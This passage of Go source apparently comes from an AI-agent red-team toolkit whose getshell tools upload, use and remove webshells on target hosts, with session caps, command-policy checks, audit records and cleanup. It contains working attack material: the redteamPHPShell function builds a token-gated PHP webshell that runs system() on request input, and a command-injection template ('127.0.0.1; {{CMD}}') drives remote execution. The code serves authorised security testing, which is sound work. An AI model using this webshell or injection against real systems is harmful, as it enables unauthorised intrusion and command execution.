		SeedExchangeID: seed.ID, AuthExchangeID: authExchange,
		MarkerHash: markerHash(db.RedteamKindWebshellHTTP, shellURL.String(), verdict.OutNonces),
		ExpiresAt:  expires, EvidenceIDs: out.EvidenceIDs, Cleanup: cleanup,
	}
	now := time.Now()
	sess.VerifiedAt = &now
	sess.LastUsedAt = &now
	id, err := handle.CreateRedteamSessionCapped(ctx, sess, db.MaxActiveRedteamSessions)
	if err != nil {
		if errors.Is(err, db.ErrRedteamSessionLimit) {
			// The shell is verified and reachable, but the task is at its session cap.
			// Remove it now; a silent leftover shell is not acceptable.
			removed, residue, note, ids := redteamUploadResidue(
				ctx, verifier, verify, param, filename, shellURL.String(), out.EvidenceIDs)
			out.EvidenceIDs, out.Removed, out.Residue = ids, removed, residue
			if !removed {
				return nil, fmt.Errorf("this task already has %d active sessions and %s", db.MaxActiveRedteamSessions, note)
			}
			return nil, fmt.Errorf("this task already has %d active sessions (close one with %s first); the uploaded file was removed again", db.MaxActiveRedteamSessions, toolGetShellClose)
		}
		// The shell is verified and reachable, but there is no session row to point
		// at it. Remove it now; a silent leftover shell is not acceptable.
		removed, residue, note, ids := redteamUploadResidue(
			ctx, verifier, verify, param, filename, shellURL.String(), out.EvidenceIDs)
		out.EvidenceIDs, out.Removed, out.Residue = ids, removed, residue
		if !removed {
			return nil, fmt.Errorf("the shell verified but the session could not be recorded (%v) and %s", err, note)
		}
		return nil, fmt.Errorf("the shell verified but the session could not be recorded (%v); the uploaded file was removed again", err)
	}
	out.SessionID, out.State, out.Verified = id, db.RedteamStateActive, true
	out.ExpiresAt = redteamNowRFC3339(expires)
	sess.ID = id
	if err := getshellRecordVerified(ctx, t, handle, id, &sess, out); err != nil {
		return getshellRollbackUnverified(ctx, t, handle, &sess, out, err)
	}
	return out, nil
}

// getshellRollbackUnverified unwinds a session whose foothold fact, capability
// fact, capability link or open audit row could not be written. A session must
// never stay active without the evidence that makes it meaningful, and a
// webshell must never stay on the target because the bookkeeping failed: the
// caller reports the failure and out.Verified stays false.
func getshellRollbackUnverified(ctx context.Context, t *ToolSet, handle *db.DB,
	sess *db.RedteamSession, out *getshellOpenOutput, cause error) (*getshellOpenOutput, error) {
	out.Verified = false
	out.ExpiresAt = ""
	if t.ts != nil {
		// A fact written before the failure must not stay live: no reader may see an
		// active foothold or a held execute_command capability for a session that was
		// rolled back. The settlement below writes the closing record.
		for _, id := range []int64{out.FootholdID, out.CapabilityID} {
			if id <= 0 {
				continue
			}
			if err := t.ts.SetNodeStateChecked(id, factRetiredState); err != nil {
				out.Note = joinNoteParts(out.Note, "a rolled-back fact could not be retired: "+err.Error())
			}
		}
	}
	rec := WireRecorderFrom(ctx)
	settler := redteamSettler{handle: handle, store: t.ts, origin: t.worker, rec: rec, intent: redteamIntent(ctx)}
	result := settler.settle(ctx, sess, true)
	out.State = result.State
	out.EvidenceIDs = append(out.EvidenceIDs, result.ExchangeIDs...)
	if result.Warning != "" {
		out.Note = joinNoteParts(out.Note, result.Warning)
	}
	switch result.State {
	case db.RedteamStateClosed:
		out.Note = joinNoteParts(out.Note, "the session was closed again because its evidence could not be recorded")
		return nil, fmt.Errorf("%s open was rolled back: the session evidence could not be recorded (%v). The session was closed again; open a new one when the record can be written", out.Kind, cause)
	case db.RedteamStateCleanupFailed:
		if result.StateWriteFailed {
			// The evidence write failed and the state could not be recorded either: the
			// session may still be active, which the operator has to know.
			return nil, fmt.Errorf("%s open was rolled back: the session evidence could not be recorded (%v) and the session state could not be updated (%s). The session may still be active; close it with %s", out.Kind, cause, result.Reason, toolGetShellClose)
		}
		out.Residue = firstNonEmpty(result.Reason, "the teardown did not complete")
		return nil, fmt.Errorf("%s open was rolled back: the session evidence could not be recorded (%v) and the target could NOT be cleaned up (%s). The operator must check the target", out.Kind, cause, out.Residue)
	}
	return nil, fmt.Errorf("%s open was rolled back: the session evidence could not be recorded (%v); the session is %s", out.Kind, cause, result.State)
}

// cmdHTTPCleanupPayload is the JSON for a cmd_http session. The template is the
// injection context, not a credential: it is stored so getshell_exec can render a
// command into it, and it is never returned by getshell_list.
func cmdHTTPCleanupPayload(template string) json.RawMessage {
	raw, err := json.Marshal(map[string]any{
		"kind": "cmd_http", "artifacts": []string{}, "template": template,
	})
	if err != nil {
		return json.RawMessage(`{}`)
	}
	return raw
}

// footholdFactForSession returns the id of a live foothold fact of this session that
// already records the given state, so a retry cannot write a duplicate closing record.
func (st *redteamSettler) footholdFactForSession(sessionID int64, state string) (int64, error) {
	if st.store == nil {
		return 0, errors.New("the exploration graph is unavailable")
	}
	nodes, err := st.store.FactsBySubtype(db.FactSubtypeFoothold)
	if err != nil {
		return 0, err
	}
	for _, n := range nodes {
		if isInactiveChainNode(n) {
			continue
		}
		var p struct {
			SessionID int64  `json:"session_id"`
			State     string `json:"state"`
		}
		if json.Unmarshal(n.Payload, &p) == nil && p.SessionID == sessionID && p.State == state {
			return n.ID, nil
		}
	}
	return 0, nil
}

// retireStaleFootholdFacts dismisses the live foothold facts of one session except the
// record that already states keepState. It runs when the closing record cannot be
// confirmed written, and it exists for the fact ledger, not for the planner: the
// overview reads its state from redteam_sessions, so it is already correct either way.
// What the retire keeps honest is the ledger itself — a fact still labelled "active"
// for a session that closed would misdescribe the verification that happened, and
// readers that consult facts directly would see a contradiction with the session row.
//
// The closing state is kept because an AddNode whose COMMIT was uncertain can report an
// error and still have written the fact: dismissing it would erase the one record that
// matches the row. An empty keepState retires every live fact of the session; it is a
// defensive branch only, since the single call site always passes the settlement state.
func (st *redteamSettler) retireStaleFootholdFacts(sessionID int64, keepState string) (int, error) {
	if st.store == nil {
		return 0, errors.New("the exploration graph is unavailable")
	}
	nodes, err := st.store.FactsBySubtype(db.FactSubtypeFoothold)
	if err != nil {
		return 0, err
	}
	retired := 0
	for _, n := range nodes {
		if isInactiveChainNode(n) {
			continue
		}
		var p struct {
			SessionID int64  `json:"session_id"`
			State     string `json:"state"`
		}
		if json.Unmarshal(n.Payload, &p) != nil || p.SessionID != sessionID {
			continue
		}
		if keepState != "" && p.State == keepState {
			continue
		}
		if err := st.store.SetNodeStateChecked(n.ID, factRetiredState); err != nil {
			return retired, err
		}
		retired++
	}
	return retired, nil
}

// redteamUploadResidue removes a file that may have landed and reports the
// outcome honestly. Every branch of getshell_open that can leave a file behind
// goes through it, so a leftover webshell is never silent.
func redteamUploadResidue(ctx context.Context, verifier *redteamSender, verify traffic.AccessExchange,
	param, filename, shellURL string, evidence []string) (removed bool, residue, note string, ids []string) {
	cleaned, reason, cleanupIDs := redteamWebshellCleanupWith(ctx, verifier, verify, param, shellURL)
	ids = append(append([]string{}, evidence...), cleanupIDs...)
	if cleaned {
		note = "the uploaded file was removed again"
		if reason != "" {
			note += " (" + reason + ")"
		}
		return true, "", note, ids
	}
	return false,
		filename + " at " + shellURL + ": " + reason,
		"the upload may have landed and could NOT be removed (" + reason + "); the operator must remove " + filename + " on the target",
		ids
}

// redteamWebshellCleanupWith runs the self-delete over an already built verifier
// sender, for the case where the shell answered the upload but not the marker.
func redteamWebshellCleanupWith(ctx context.Context, verifier *redteamSender, verify traffic.AccessExchange, param, shellURL string) (bool, string, []string) {
	if verifier == nil {
		return false, "no request sender is available", nil
	}
	if !redteamSameOrigin(shellURL, verify.URL) {
		return false, "the cleanup request would leave the session origin", nil
	}
	x, err := traffic.WithProbeValue(verify, traffic.ProbeInQuery, param, redteamCleanupValue)
	if err != nil {
		return false, "the cleanup value could not be placed: " + err.Error(), nil
	}
	req, err := verifier.request(x)
	if err != nil {
		return false, err.Error(), nil
	}
	answer, shown, derr := verifier.deliver(req, true)
	ids := []string{}
	if shown.ExchangeID != "" {
		ids = append(ids, shown.ExchangeID)
	}
	if derr != nil {
		return false, "the cleanup request was not completed: " + derr.Error(), ids
	}
	if strings.Contains(string(answer.Body), "ARTEX-REMOVED") {
		return true, "", ids
	}
	if answer.Status == 404 {
		return true, "the shell already answers 404, so it is gone", ids
	}
	return false, fmt.Sprintf("the cleanup request answered status %d", answer.Status), ids
}

// taskIDOf is the task attribution string of the run.
func taskIDOf(ctx context.Context) string { return strings.TrimSpace(wireTaskID(ctx)) }

// redteamEvidenceHooks lets a test fail one specific evidence write of
// getshell_open. It is nil in production (the same pattern as
// settingsBeforeSaveLockHook in the server package), so a rollback path can be
// exercised without a broken database.
var redteamEvidenceHooks struct {
	FootholdNode   func() error
	CapabilityNode func() error
	AuditRow       func() error
	// StateWrite fails the session state update, so the fail-closed path can be
	// exercised.
	StateWrite func() error
	// CapabilityLink fails SetRedteamSessionCapability, the step after the
	// capability fact exists.
	CapabilityLink func() error
	// SettleAudit fails the close/cleanup audit rows written by the settlement.
	SettleAudit func() error
	// RetireCapability fails the state change that retires a held capability.
	RetireCapability func() error
	// ClosingCapabilityNode fails the closing capability fact written by the settlement.
	ClosingCapabilityNode func() error
	// ClosingFootholdNode fails the closing foothold fact written by the settlement.
	ClosingFootholdNode func() error
	// FootholdSessionRead overrides the session lookup the planner's foothold overview
	// performs, so a transient read failure can be exercised. nil means the real store.
	FootholdSessionRead func(ctx context.Context, id int64) (*db.RedteamSession, error)
}

// redteamStateCtx is the context for a session state write. It is detached from
// the caller's deadline: a session that has to be marked stale or closed must be
// marked even when the request that triggered it already timed out.
func redteamStateCtx() (context.Context, context.CancelFunc) {
	return context.WithTimeout(context.Background(), 5*time.Second)
}

// markRedteamSessionState writes one session state with a detached context and
// reports a failure instead of swallowing it.
func markRedteamSessionState(handle *db.DB, sessionID int64, state string) error {
	if handle == nil {
		return errors.New("database unavailable")
	}
	if redteamEvidenceHooks.StateWrite != nil {
		if err := redteamEvidenceHooks.StateWrite(); err != nil {
			return err
		}
	}
	ctx, cancel := redteamStateCtx()
	defer cancel()
	return handle.SetRedteamSessionState(ctx, sessionID, state, nil)
}

// getshellRecordVerified writes the foothold fact, the execute_command
// capability and the open action, and links the session to the capability node.
func getshellRecordVerified(ctx context.Context, t *ToolSet, handle *db.DB, sessionID int64, sess *db.RedteamSession, out *getshellOpenOutput) error {
	footholdPayload := map[string]any{
		"subtype":      db.FactSubtypeFoothold,
		"session_id":   sessionID,
		"kind":         sess.Kind,
		"state":        db.RedteamStateActive,
		"host":         sess.Host,
		"url":          sess.URL,
		"verified":     true,
		"verified_at":  redteamNowRFC3339(*sess.VerifiedAt),
		"expires_at":   redteamNowRFC3339(sess.ExpiresAt),
		"marker_hash":  sess.MarkerHash,
		"evidence_ids": out.EvidenceIDs,
	}
	intent := redteamIntent(ctx)
	// Lineage edges are bookkeeping: a failure is reported, not fatal.
	note := func(text string) { out.Note = joinNoteParts(out.Note, text) }
	if redteamEvidenceHooks.FootholdNode != nil {
		if err := redteamEvidenceHooks.FootholdNode(); err != nil {
			return fmt.Errorf("the foothold fact could not be written: %w", err)
		}
	}
	footholdID, err := t.ts.AddNode(db.KindFact, footholdPayload, 0, "confirmed", t.worker, nil)
	if err != nil {
		return fmt.Errorf("the session is open but the foothold fact could not be recorded: %w", err)
	}
	out.FootholdID = footholdID
	if intent > 0 {
		if err := t.ts.Link(intent, db.RelYields, footholdID); err != nil {
			note("the foothold could not be linked to the intent: " + err.Error())
		}
	}
	capPayload := map[string]any{
		"subtype":      db.FactSubtypeCapability,
		"status":       "held",
		"holder":       fmt.Sprintf("foothold:%d", sessionID),
		"verb":         "execute_command",
		"object":       sess.Host,
		"evidence":     fmt.Sprintf("verified command execution through %s on %s (session %d)", sess.Kind, sess.Host, sessionID),
		"confidence":   "observed",
		"verified":     true,
		"proving_ids":  []int64{footholdID},
		"traffic_refs": out.EvidenceIDs,
	}
	if redteamEvidenceHooks.CapabilityNode != nil {
		if err := redteamEvidenceHooks.CapabilityNode(); err != nil {
			return fmt.Errorf("the execute_command capability could not be recorded: %w", err)
		}
	}
	capID, cerr := t.ts.AddNode(db.KindFact, capPayload, 0, "confirmed", t.worker, nil)
	if cerr != nil {
		return fmt.Errorf("the session is open but the execute_command capability could not be recorded: %w", cerr)
	}
	out.CapabilityID = capID
	sess.CapabilityNodeID = capID
	// The session row must point at the capability: getshell_close reloads the row
	// from the database, so without this link the held capability would never be
	// retired. It is therefore fatal, unlike the lineage edges below.
	if redteamEvidenceHooks.CapabilityLink != nil {
		if err := redteamEvidenceHooks.CapabilityLink(); err != nil {
			return fmt.Errorf("the session's capability link could not be stored: %w", err)
		}
	}
	if err := handle.SetRedteamSessionCapability(ctx, sessionID, capID); err != nil {
		return fmt.Errorf("the session's capability link could not be stored: %w", err)
	}
	if err := t.ts.Link(footholdID, db.RelDerivedFrom, capID); err != nil {
		note("the foothold could not be linked to the capability: " + err.Error())
	}
	if intent > 0 {
		if err := t.ts.Link(intent, db.RelYields, capID); err != nil {
			note("the capability could not be linked to the intent: " + err.Error())
		}
	}
	if redteamEvidenceHooks.AuditRow != nil {
		if err := redteamEvidenceHooks.AuditRow(); err != nil {
			return fmt.Errorf("the open audit row could not be written: %w", err)
		}
	}
	if _, err := handle.AddRedteamSessionAction(ctx, db.RedteamSessionAction{
		SessionID: sessionID, TaskID: sess.TaskID, IntentID: intent,
		Action: db.RedteamActionOpen, Status: "verified", ExchangeIDs: out.EvidenceIDs,
	}); err != nil {
		return fmt.Errorf("the session is open but the audit row could not be written: %w", err)
	}
	return nil
}

// redteamPHPShell builds a minimal, token-gated PHP webshell.
func redteamPHPShell(param string) (headerName, token, shell string, err error) {
	nonce, err := markerNonce()
	if err != nil {
		return "", "", "", err
	}
	token = nonce
	headerName = "X-Artex-" + nonce[:8]
	shell = "<?php\n" +
		"$t='" + token + "';\n" +
		"$h='" + strings.ToUpper(strings.ReplaceAll(headerName, "-", "_")) + "';\n" +
		"if((isset($_SERVER['HTTP_'.$h])?$_SERVER['HTTP_'.$h]:'')!==$t){http_response_code(404);exit;}\n" +
		"$p='" + param + "';\n" +
		"if(isset($_REQUEST[$p])){\n" +
		"  if($_REQUEST[$p]==='" + redteamCleanupValue + "'){@unlink(__FILE__);echo 'ARTEX-REMOVED';exit;}\n" +
		"  system($_REQUEST[$p]);\n" +
		"}\n"
	return headerName, token, shell, nil
}

// redteamMultipartBody builds the upload body and its Content-Type header.
func redteamMultipartBody(field, filename, contentType, content string) ([]byte, string, error) {
	var buf bytes.Buffer
	w := multipart.NewWriter(&buf)
	part, err := w.CreatePart(map[string][]string{
		"Content-Disposition": {fmt.Sprintf(`form-data; name=%q; filename=%q`, field, filename)},
		"Content-Type":        {contentType},
	})
	if err != nil {
		return nil, "", err
	}
	if _, err := part.Write([]byte(content)); err != nil {
		return nil, "", err
	}
	if err := w.Close(); err != nil {
		return nil, "", err
	}
	return buf.Bytes(), w.FormDataContentType(), nil
}

func redteamReplaceHeader(in []traffic.HARHeader, name, value string) []traffic.HARHeader {
	out := make([]traffic.HARHeader, 0, len(in)+1)
	replaced := false
	for _, h := range in {
		if strings.EqualFold(strings.TrimSpace(h.Name), name) {
			if !replaced {
				out = append(out, traffic.HARHeader{Name: name, Value: value})
				replaced = true
			}
			continue
		}
		out = append(out, h)
	}
	if !replaced {
		out = append(out, traffic.HARHeader{Name: name, Value: value})
	}
	return out
}

func redteamDropFraming(in []traffic.HARHeader) []traffic.HARHeader {
	out := make([]traffic.HARHeader, 0, len(in))
	for _, h := range in {
		switch strings.ToLower(strings.TrimSpace(h.Name)) {
		case "content-length", "transfer-encoding":
			continue
		}
		out = append(out, h)
	}
	return out
}

func redteamHostOf(rawURL string) string {
	u, err := url.Parse(strings.TrimSpace(rawURL))
	if err != nil {
		return ""
	}
	return u.Hostname()
}

// --- getshell_exec ---

type getshellExecInput struct {
	SessionID      int64  `json:"session_id"`
	Command        string `json:"command"`
	TimeoutS       int    `json:"timeout_s"`
	MaxOutputBytes int    `json:"max_output_bytes"`
}

type getshellExecOutput struct {
	SessionID   int64    `json:"session_id"`
	Status      string   `json:"status"`
	Output      string   `json:"output,omitempty"`
	OutputBytes int      `json:"output_bytes"`
	Truncated   bool     `json:"truncated,omitempty"`
	HTTPStatus  int      `json:"http_status,omitempty"`
	ExchangeIDs []string `json:"exchange_ids"`
	Reason      string   `json:"reason,omitempty"`
}

func (t *ToolSet) getshellExecTool() actool.CoreTool {
	return actool.Build(actool.Spec{
		Name: toolGetShellExec,
		Description: "Run one bounded command on an opened GetShell session and return its output. The command is checked against a policy before anything is sent: destructive, persistence, privilege-escalation, mass-collection and outbound commands are refused (use ask_operator instead). The rendered request is checked as well, so a fixed template cannot hide a refused command. " +
			"Limits: 1024 bytes of command, 30 seconds, 64 KiB of output, 100 executions per session. Every execution is recorded as task evidence and audited as a digest. A policy or lease refusal leaves the session healthy; only a transport failure, a lost evidence exchange or an unrecorded answer marks it stale. A 4xx/5xx answer is reported as http_error, never as command output.",
		Schema: obj(map[string]any{
			"session_id":       map[string]any{"type": "integer", "description": "id from getshell_open or getshell_list"},
			"command":          str("the shell command, at most 1024 bytes; prefer id, whoami, hostname, uname -a, pwd, ls, ps"),
			"timeout_s":        map[string]any{"type": "integer", "minimum": 1, "maximum": int(db.RedteamExecTimeout.Seconds())},
			"max_output_bytes": map[string]any{"type": "integer", "minimum": 1, "maximum": db.MaxRedteamOutputBytes},
		}, "session_id", "command"),
		ReadOnly: func(json.RawMessage) bool { return false },
		Permissions: func(context.Context, json.RawMessage, permission.Context) permission.Decision {
			return permission.Allowed()
		},
		Run: func(ctx context.Context, input json.RawMessage, _ *actool.ToolContext) (actool.Result, error) {
			var in getshellExecInput
			if err := json.Unmarshal(input, &in); err != nil {
				return actool.Errorf("invalid " + toolGetShellExec + " input: " + err.Error()), nil
			}
			out, err := runGetShellExec(ctx, t, in)
			if err != nil {
				return actool.Errorf(toolGetShellExec + ": " + err.Error()), nil
			}
			b, err := json.Marshal(out)
			if err != nil {
				return actool.Errorf(toolGetShellExec + ": the result could not be encoded"), nil
			}
			if out.Status != "ok" {
				return actool.Errorf(string(b)), nil
			}
			return actool.Text(string(b)), nil
		},
	})
}

func runGetShellExec(ctx context.Context, t *ToolSet, in getshellExecInput) (*getshellExecOutput, error) {
	rec, err := redteamGate(ctx, toolGetShellExec)
	if err != nil {
		return nil, err
	}
	ctx = WithWireRecorder(ctx, rec)
	reader, trafficTask, err := wafEvidenceReader(ctx, rec)
	if err != nil {
		return nil, err
	}
	sess, handle, err := redteamSessionFor(ctx, t, in.SessionID)
	if err != nil {
		return nil, err
	}
	out := &getshellExecOutput{SessionID: in.SessionID, ExchangeIDs: []string{}}
	now := time.Now()
	// refuse sets the outcome first and only then appends what could not be recorded,
	// so no path claims "audited" or "marked stale" when the write actually failed.
	refuse := func(status, reason, auditStatus string) {
		out.Status, out.Reason = status, reason
		if warning := auditExecRefusal(ctx, handle, sess, in.Command, auditStatus); warning != "" {
			out.Reason = strings.TrimSpace(out.Reason + "; " + warning)
		}
	}
	if sess.State != db.RedteamStateActive {
		// The session is resolved, so every refusal from here on is audited.
		refuse("refused", "the session is "+sess.State+", not active", "refused:not_active")
		return out, nil
	}
	if redteamSessionExpired(sess, now) {
		if err := markRedteamSessionState(handle, sess.ID, db.RedteamStateStale); err != nil {
			refuse("refused", "the session expired but could not be marked stale ("+err.Error()+"); it may still answer getshell_exec. Close it with "+toolGetShellClose, "refused:expired")
			return out, nil
		}
		refuse("refused", "the session expired; it was marked stale. Open a new one", "refused:expired")
		return out, nil
	}
	if category, reason := redteamCommandRefusal(in.Command); category != "" {
		refuse("refused", reason+"; use ask_operator for this", "refused:"+category)
		return out, nil
	}
	// The execution slot is reserved atomically (count and insert in one
	// transaction under a per-session lock), so concurrent workers cannot both pass
	// the cap. The row starts as "pending" and is completed below.
	actionID, err := handle.ReserveRedteamExec(ctx, sess.ID, sess.TaskID, redteamIntent(ctx),
		in.Command, db.MaxRedteamExecPerSession)
	if err != nil {
		if errors.Is(err, db.ErrRedteamExecLimit) {
			refuse("refused", fmt.Sprintf("this session reached the %d-execution limit; close it and open a new one", db.MaxRedteamExecPerSession), "refused:exec_limit")
			return out, nil
		}
		return nil, fmt.Errorf("the execution slot could not be reserved: %w", err)
	}
	complete := func(status string, outputHash string, outputLen int, ids []string) {
		if err := handle.CompleteRedteamSessionAction(ctx, actionID, status, ids, outputHash, outputLen); err != nil {
			out.Reason = strings.TrimSpace(out.Reason + "; the execution audit row could not be completed: " + err.Error())
			slog.Error("[redteam] exec audit row could not be completed", "action", actionID, "err", err)
		}
	}
	limit := in.MaxOutputBytes
	if limit <= 0 || limit > db.MaxRedteamOutputBytes {
		limit = db.MaxRedteamOutputBytes
	}
	timeout := db.RedteamExecTimeout
	if in.TimeoutS > 0 && time.Duration(in.TimeoutS)*time.Second < timeout {
		timeout = time.Duration(in.TimeoutS) * time.Second
	}
	execCtx, cancel := context.WithTimeout(ctx, timeout)
	defer cancel()

	// A fresh read of the seed exchange keeps a deleted or expired session from
	// being replayed: the authentication is never cached.
	seed, err := redteamExchange(execCtx, reader, trafficTask, sess.SeedExchangeID)
	if err != nil {
		stateErr := markRedteamSessionState(handle, sess.ID, db.RedteamStateStale)
		if stateErr != nil {
			out.Status = "stale"
			out.Reason = "the seed exchange is gone and the session could not be marked stale (" + stateErr.Error() + "); it may still look active. Close it with " + toolGetShellClose
		} else {
			out.Status, out.Reason = "stale", "the seed exchange is gone; the session was marked stale"
		}
		complete("stale:seed_missing", "", 0, nil)
		return out, nil
	}
	req, err := getshellExecRequest(execCtx, reader, trafficTask, sess, seed, in.Command)
	if err != nil {
		// A rendered command refused by policy, an unusable authentication exchange
		// or a cross-origin refusal all land here: the reserved row records it and
		// nothing was sent.
		out.Status, out.Reason = "refused", err.Error()
		complete("refused:request", "", 0, nil)
		return out, nil
	}
	sender := newRedteamSender(execCtx, toolGetShellExec, req.base)
	wireReq, err := sender.request(req.request)
	if err != nil {
		out.Status, out.Reason = "refused", err.Error()
		complete("refused:request", "", 0, nil)
		return out, nil
	}
	answer, shown, derr := sender.deliver(wireReq, true)
	if shown.ExchangeID != "" {
		out.ExchangeIDs = append(out.ExchangeIDs, shown.ExchangeID)
	}
	if derr != nil {
		kind := redteamFailureKind(derr)
		switch {
		case kind == redteamFailureRateLimited:
			out.Status, out.Reason = "rate_limited", "a rate limit answered; the session is unchanged"
		case redteamSessionUnhealthy(kind):
			if serr := markRedteamSessionState(handle, sess.ID, db.RedteamStateStale); serr != nil {
				out.Status = "stale"
				out.Reason = "the session did not answer (" + derr.Error() + ") and could not be marked stale (" + serr.Error() + "); it may still look active"
				complete(out.Status, "", 0, out.ExchangeIDs)
				return out, nil
			}
			out.Status, out.Reason = "stale", "the session did not answer ("+derr.Error()+"); it was marked stale"
		default:
			// A policy or lease refusal sent nothing: the session is still healthy.
			out.Status, out.Reason = "not_sent", derr.Error()
		}
		complete(out.Status, "", 0, out.ExchangeIDs)
		return out, nil
	}
	if answer.Status >= 400 {
		status, reason := "http_error", fmt.Sprintf("the session answered status %d; its body is not command output", answer.Status)
		if sess.Kind == db.RedteamKindWebshellHTTP && answer.Status == 404 {
			if serr := markRedteamSessionState(handle, sess.ID, db.RedteamStateStale); serr != nil {
				out.Status, out.Reason = "stale", "the webshell answers 404, so it is gone, but the session could not be marked stale ("+serr.Error()+")"
			} else {
				out.Status, out.Reason = "stale", "the webshell answers 404, so it is gone; the session was marked stale"
			}
		} else {
			out.Status, out.Reason = status, reason
		}
		out.HTTPStatus = answer.Status
		complete(out.Status, "", 0, out.ExchangeIDs)
		return out, nil
	}
	output := answer.Body
	truncated := false
	if len(output) > limit {
		output = output[:limit]
		truncated = true
	}
	out.Status = "ok"
	out.HTTPStatus = answer.Status
	out.Output = string(output)
	out.OutputBytes = len(output)
	out.Truncated = truncated
	if strings.TrimSpace(out.Output) == "" {
		out.Status = "no_output"
		out.Reason = "the command returned no visible output; it may have run without printing anything"
	}
	renewed := now.Add(db.RedteamSessionTTLDefault)
	if renewed.After(sess.ExpiresAt) {
		renewed = sess.ExpiresAt
	}
	if err := handle.TouchRedteamSession(ctx, sess.ID, now, renewed); err != nil {
		out.Reason = strings.TrimSpace(out.Reason + "; the session's last-used time could not be updated: " + err.Error())
	}
	if err := handle.AppendRedteamSessionEvidence(ctx, sess.ID, out.ExchangeIDs); err != nil {
		out.Reason = strings.TrimSpace(out.Reason + "; the session evidence list could not be updated: " + err.Error())
	}
	complete(out.Status, redteamHashHex([]byte(out.Output)), out.OutputBytes, out.ExchangeIDs)
	return out, nil
}

// auditExecRefusal records a refused or failed execution without storing the
// command text.
func auditExecRefusal(ctx context.Context, handle *db.DB, sess *db.RedteamSession, command, status string) string {
	// The run attribution has to be read before the detached context replaces ctx,
	// which carries no RunInfo.
	intent := redteamIntent(ctx)
	stateCtx, cancel := redteamStateCtx()
	defer cancel()
	if _, err := handle.AddRedteamSessionAction(stateCtx, db.RedteamSessionAction{
		SessionID: sess.ID, TaskID: sess.TaskID, IntentID: intent,
		Action: db.RedteamActionExec, CommandSHA256: redteamHashHex([]byte(command)),
		CommandLen: len(command), Status: status,
	}); err != nil {
		slog.Error("[redteam] a refused execution could not be audited", "session", sess.ID, "err", err)
		return "the refusal could not be audited: " + err.Error()
	}
	return ""
}

// getshellExecResult is the request an exec will send plus the exchange whose
// headers it reuses.
type getshellExecResult struct {
	base    traffic.AccessExchange
	request traffic.AccessExchange
}

// getshellExecRequest renders the exec request for a session. A webshell session
// re-reads its authentication headers (including the per-shell token) from the
// recorded marker exchange, which is why no token is stored in the session row.
func getshellExecRequest(ctx context.Context, reader accessExchangeReader, trafficTask int64, sess *db.RedteamSession,
	seed traffic.AccessExchange, command string) (getshellExecResult, error) {
	switch sess.Kind {
	case db.RedteamKindCmdHTTP:
		// The command is rendered into the injection context the session was
		// opened with ("127.0.0.1; {{CMD}}"), not substituted as a bare value:
		// otherwise the application would never reach a command.
		value := command
		if strings.TrimSpace(sess.RenderTemplate) != "" {
			if strings.Count(sess.RenderTemplate, "{{CMD}}") != 1 {
				return getshellExecResult{}, errors.New("the session template is malformed; close the session and open a new one")
			}
			value = strings.Replace(sess.RenderTemplate, "{{CMD}}", command, 1)
		}
		if category, reason := redteamRenderedRefusal(value); category != "" {
			return getshellExecResult{}, fmt.Errorf("the rendered command was refused by policy (%s): %s", category, reason)
		}
		req, err := traffic.WithProbeValue(seed, sess.Location, sess.Param, value)
		if err != nil {
			return getshellExecResult{}, fmt.Errorf("the command could not be placed in %q: %w", sess.Param, err)
		}
		return getshellExecResult{base: seed, request: req}, nil
	case db.RedteamKindWebshellHTTP:
		if strings.TrimSpace(sess.AuthExchangeID) == "" {
			return getshellExecResult{}, errors.New("the session has no authentication exchange; it cannot be used")
		}
		auth, err := reader.AccessExchange(ctx, trafficTask, sess.AuthExchangeID)
		if err != nil {
			return getshellExecResult{}, errors.New("the authentication exchange of this session cannot be read; it cannot be used")
		}
		if !redteamSameOrigin(auth.URL, sess.URL) {
			return getshellExecResult{}, errors.New("the recorded authentication belongs to another origin than the session; it cannot be used")
		}
		req, err := traffic.WithProbeValue(auth, traffic.ProbeInQuery, sess.Param, command)
		if err != nil {
			return getshellExecResult{}, fmt.Errorf("the command could not be placed in %q: %w", sess.Param, err)
		}
		req.Body = nil
		req.Method = http.MethodGet
		req.Headers = redteamDropFraming(req.Headers)
		return getshellExecResult{base: auth, request: req}, nil
	}
	return getshellExecResult{}, fmt.Errorf("unsupported session kind %q", sess.Kind)
}

// --- getshell_close ---

type getshellCloseInput struct {
	SessionID int64 `json:"session_id"`
	Cleanup   *bool `json:"cleanup"`
}

type getshellCloseOutput struct {
	SessionID   int64    `json:"session_id"`
	State       string   `json:"state"`
	Cleaned     bool     `json:"cleaned"`
	Reason      string   `json:"reason,omitempty"`
	ExchangeIDs []string `json:"exchange_ids"`
	Note        string   `json:"note,omitempty"`
}

func (t *ToolSet) getshellCloseTool() actool.CoreTool {
	return actool.Build(actool.Spec{
		Name: toolGetShellClose,
		Description: "Close a GetShell session and clean up after it. A webshell session asks the uploaded file to delete itself and verifies the answer; a cmd_http session has no artifact to remove. Success moves the session to closed, a failed teardown to cleanup_failed with an operator-visible note, and the answer reports the outcome recorded for the session rather than a claim. " +
			"cleanup=false is refused for a webshell session: leaving an uploaded shell behind is not a cleanup. Always close a session you opened: an open foothold is state on the target.",
		Schema: obj(map[string]any{
			"session_id": map[string]any{"type": "integer"},
			"cleanup":    map[string]any{"type": "boolean", "description": "default true; cleanup=false is refused for a webshell session"},
		}, "session_id"),
		ReadOnly: func(json.RawMessage) bool { return false },
		Permissions: func(context.Context, json.RawMessage, permission.Context) permission.Decision {
			return permission.Allowed()
		},
		Run: func(ctx context.Context, input json.RawMessage, _ *actool.ToolContext) (actool.Result, error) {
			var in getshellCloseInput
			if err := json.Unmarshal(input, &in); err != nil {
				return actool.Errorf("invalid " + toolGetShellClose + " input: " + err.Error()), nil
			}
			out, err := runGetShellClose(ctx, t, in)
			if err != nil {
				return actool.Errorf(toolGetShellClose + ": " + err.Error()), nil
			}
			b, err := json.Marshal(out)
			if err != nil {
				return actool.Errorf(toolGetShellClose + ": the result could not be encoded"), nil
			}
			if out.State == db.RedteamStateCleanupFailed {
				return actool.Errorf(string(b)), nil
			}
			return actool.Text(string(b)), nil
		},
	})
}

func runGetShellClose(ctx context.Context, t *ToolSet, in getshellCloseInput) (*getshellCloseOutput, error) {
	rec, err := redteamGate(ctx, toolGetShellClose)
	if err != nil {
		return nil, err
	}
	ctx = WithWireRecorder(ctx, rec)
	sess, handle, err := redteamSessionFor(ctx, t, in.SessionID)
	if err != nil {
		return nil, err
	}
	doCleanup := in.Cleanup == nil || *in.Cleanup
	if !doCleanup && sess.Kind == db.RedteamKindWebshellHTTP && sess.State != db.RedteamStateClosed {
		return nil, errors.New("cleanup=false is refused for a webshell session: the uploaded file has to be removed. Use cleanup=true, or remove the file yourself and record why")
	}
